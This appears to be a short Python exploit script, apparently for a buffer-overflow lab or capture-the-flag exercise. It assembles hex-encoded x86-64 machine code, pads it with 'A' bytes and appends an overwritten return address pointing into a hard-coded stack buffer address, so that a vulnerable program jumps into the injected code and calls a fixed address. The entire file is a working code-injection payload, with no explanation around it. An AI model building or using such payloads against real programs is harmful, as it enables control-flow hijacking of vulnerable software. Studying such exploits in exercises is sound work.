import sys
import struct

code = bytes.fromhex(
    "bf 04 00 00 00 "
    "68 87 1a 40 00 "
    "c3"
)

padding = b"A" * (24 - len(code))

buffer_addr = 0x721000800fd0
return_addr = struct.pack("<Q", buffer_addr)

payload = code + padding + return_addr

sys.stdout.buffer.write(payload)
